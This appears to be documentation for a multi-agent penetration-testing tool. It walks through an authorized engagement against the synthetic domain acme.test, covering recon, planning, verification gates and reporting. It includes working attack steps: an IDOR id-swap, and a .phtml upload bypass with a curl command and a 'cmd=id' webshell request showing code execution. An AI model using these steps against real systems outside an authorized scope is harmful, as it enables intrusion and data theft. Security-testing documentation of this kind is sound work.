# Walkthrough: one engagement, two rounds

Synthetic target on a reserved domain. It exists to show the shape of a run, not
to teach the exploit. Commands are real; ids differ per engagement.

## Operator input

    Target: acme.test (authorized, bug bounty scope: *.acme.test, api.acme.test)
    Agent count: 3

Coordinator asks the count first, confirms authorization, then:

    S=~/.hermes/skills/security/artex-mode/scripts
    $S/init_workspace.sh acme.test 3 "acme.test,*.acme.test" ./eng/acme

    initialised /home/kali/eng/acme target=acme.test
    ARTEX READY

## Round 0: seed

    G="$S/artex_graph.py --workspace ./eng/acme"
    $G asset-add --type root_domain --value acme.test --source "operator scope"   # a1
    $G asset-add --type subdomain --value api.acme.test --parent a1                # a2
    $G asset-add --type subdomain --value app.acme.test --parent a1                # a3

    $G goal add --title "Prove cross-tenant data access on the user API" \
      --done-when "user B's record read with user A's token, both responses saved"  # g1
    $G goal add --title "Find an unauthenticated entry point on app.acme.test" \
      --done-when "a pre-auth request that yields code execution or session access" # g2

    $G intent-add --title "Subdomain + endpoint inventory" --goal g1 --asset a1 \
      --priority 90 --method "passive then active bbot, httpx" --skill bbot-recon   # i1
    $G intent-add --title "Map the SPA API surface" --goal g1 --asset a3 \
      --priority 85 --method "bundle parse + unauth probe" --skill api-recon        # i2
    $G intent-add --title "Fingerprint app.acme.test stack" --goal g2 --asset a3 \
      --priority 70 --method "headers, error pages, static paths" --skill pentest   # i3

Frontier now holds i1, i2, i3. Dispatch three workers in one call. Each packet
names its workspace, its `workers/wN/` directory, the playbook, and the return
schema. Ten minutes later three summaries arrive together.

## Round 0: results

W1 closed i1 done and added:

    a4  ip       203.0.113.10
    a5  service  443/https (nginx 1.24, PHP 8.2.18)
    a6  endpoint https://app.acme.test/upload.php
    a7  endpoint https://api.acme.test/v1/users
    f1  "app.acme.test runs PHP 8.2.18, below the php2shell fix line"   source tool_output

W2 closed i2 done, added f2 (source target_response) "GET /v1/users returns 401
without a token but 200 with any valid token, and the body is the full tenant
list", plus a hint h1 "response includes internal account ids, worth an IDOR
pass", plus a coverage row: `/v1/users` BOLA needs_follow_up.

W3 closed i3 done, added f3 (source target_response) "upload.php accepts
multipart without auth and returns a JSON status object", dead end `app-cors`
"no ACAO on preflight", and a coverage row: app.acme.test CORS ruled_out, reason
"no ACAO header on preflight or simple request".

Reconcile: three closed intents, all with evidence. No findings yet. Coverage
jumps to 5 of 7 assets. Re-plan:

    $G intent-add --title "Test IDOR on /v1/users/{id}" --goal g1 --asset a7 \
      --prereq f2 --priority 95 --method "two accounts, swap id" --skill api-security  # i4
    $G intent-add --title "Audit upload.php for unrestricted file write" --goal g2 \
      --asset a6 --prereq f3 --priority 90 --method "extension/MIME bypass, then read back" --skill pentest  # i5
    $G intent-add --title "Inventory api.acme.test endpoints from bundle" --goal g1 \
      --asset a2 --priority 60 --skill api-recon                                        # i6
    $G round

## Round 1

W1 claims i4 (prereq f2 satisfied). Creates a second account in the authorized
test tenant, swaps the object id, saves both responses, writes:

    d1  finding high CWE-639 "BOLA: any user reads any profile"
        cvss "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N"  -> 8.1 High (computed)
        measured "2 of 2 swapped ids returned a foreign tenant row; admin id 403"
        proof_basis executed-live
        poc_prereq "Two accounts in different tenants"
        poc_step "Sign in as user A, open Profile -> Network shows GET /v1/users/1 (200)"
        poc_step "Change the id to 2 -> 200 with user B's email and name"
        evidence workers/w1/raw/w1_idor_a.txt, workers/w1/raw/w1_idor_b.txt

W2 claims i5, finds the upload rejects `.php` but accepts `.phtml` with a GIF
header, writes a controlled file and reads it back through the same vhost:

    d2  finding critical CWE-434 "Unauthenticated upload of executable .phtml"
        cvss "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"  -> 9.8 Critical
        measured "1 of 6 extension variants (phtml, GIF header) executed; 5 rejected"
        proof_basis executed-live
        counterevidence "php, php5, php7, phar and .htaccess all rejected"
        poc_prereq "curl on the tester's machine"
        poc_step "curl -F file=@proof.phtml;type=image/gif https://app.acme.test/upload.php -> 200 ok"
        poc_step "Open /uploads/proof.phtml?cmd=id -> uid=33(www-data)"

W3 claims i6 and posts a credential found in a JS source map:

    cred-1  key=svc_reporting kind=password asset=a2 status=untested
            value_ref=bb/secrets/svc_reporting.txt

Reconcile. Coordinator reruns both decisive steps itself:

    curl -s -H "Authorization: Bearer <redacted-A>" https://api.acme.test/v1/users/2
    -> 200, body contains account 2's email (different tenant)
    curl -s https://app.acme.test/uploads/<name>.phtml?cmd=id
    -> uid=33(www-data)

The single PoC Verifier writes one readable script per finding under
`pocs/d1/poc.py` and `pocs/d2/poc.py`, then runs the harness gate twice:

    $G poc-run --id d1 --script pocs/d1/poc.py --env LAB_URL=https://api.acme.test \
      --secret-env ARTEX_TOKEN_A=bb/secrets/alice_token.txt
    $G poc-run --id d2 --script pocs/d2/poc.py --env LAB_URL=https://app.acme.test
    $G verify --id d1 --evidence evidence/parsed/verify_d1.txt \
      --repro "curl ... /v1/users/2 with user A token" --actor verifier
    $G verify --id d2 --evidence evidence/parsed/verify_d2.txt \
      --repro "GET /uploads/x.phtml?cmd=id" --actor verifier

Each gate prints `POC PASS` only after attack printed `POC-CONFIRMED` and the
control printed `POC-CONTROL-CLEAN`; `verify` refuses without that gate and a
fresh replay from a different actor. The credential stays `untested`: no
authenticated surface was tried against it yet, so nobody claims it works.
    $G goal met --id g1 --evidence "d1" --actor coordinator
    $G goal met --id g2 --evidence "d2" --actor coordinator
    $G bb-post --topic credentials --key svc_reporting \
      --value-ref bb/secrets/svc_reporting.txt --kind password \
      --principal svc_reporting --asset a2 --status untested --actor w3

Both goals are met on an artifact, not on a summary: `goal met` would have
refused without `--evidence`.

## Stop and report

The objective is satisfied and the round budget is half spent; the coordinator
stops rather than gold-plating.

    $G export
    $G status
    $G coverage list
    $G render --out reports/draft-findings.md

    ROUND 2 | agents 3 | target acme.test
    goals    : 2 met / 2 total
    intents  : frontier 2 | claimed 0 | done 6 | failed 1 | parked 0
    facts    : 7 | source: target 4, tool 2, inferred 1
    findings : 0 open | 2 verified
    assets   : 7 | tested 71% (5/7)
    coverage : ledger 4 rows | 0 gaps
    blackboard: creds 1 (0 valid) | access 0 | dead ends 1

Report: two verified findings (critical upload RCE, high BOLA), both with a
measured impact, coverage tables built from the ledger (what was tested per
class, what was ruled out and why, and the two assets never touched), dead end
list, and the untested credential called out as a lead for the next engagement
rather than a result.

## What the example demonstrates

- The count was asked before anything ran.
- Every worker got one intent and returned a delta.
- The graph, not the summaries, is what the next round read.
- Facts were recorded with a source, so "the target told us" and "we inferred
  it" never blur together in the report.
- The PoC Verifier ran an attack+control gate and an independent replay before
  either finding was verified; each carried a measured impact and a readable
  executable POC, not an adjective.
- The CORS dead end was a coverage row with a reason, so "nothing found" reads
  as work; the two untouched assets are named as gaps rather than implied clean.
- One credential discovered but not validated stayed `untested`; the report did
  not inflate it into access.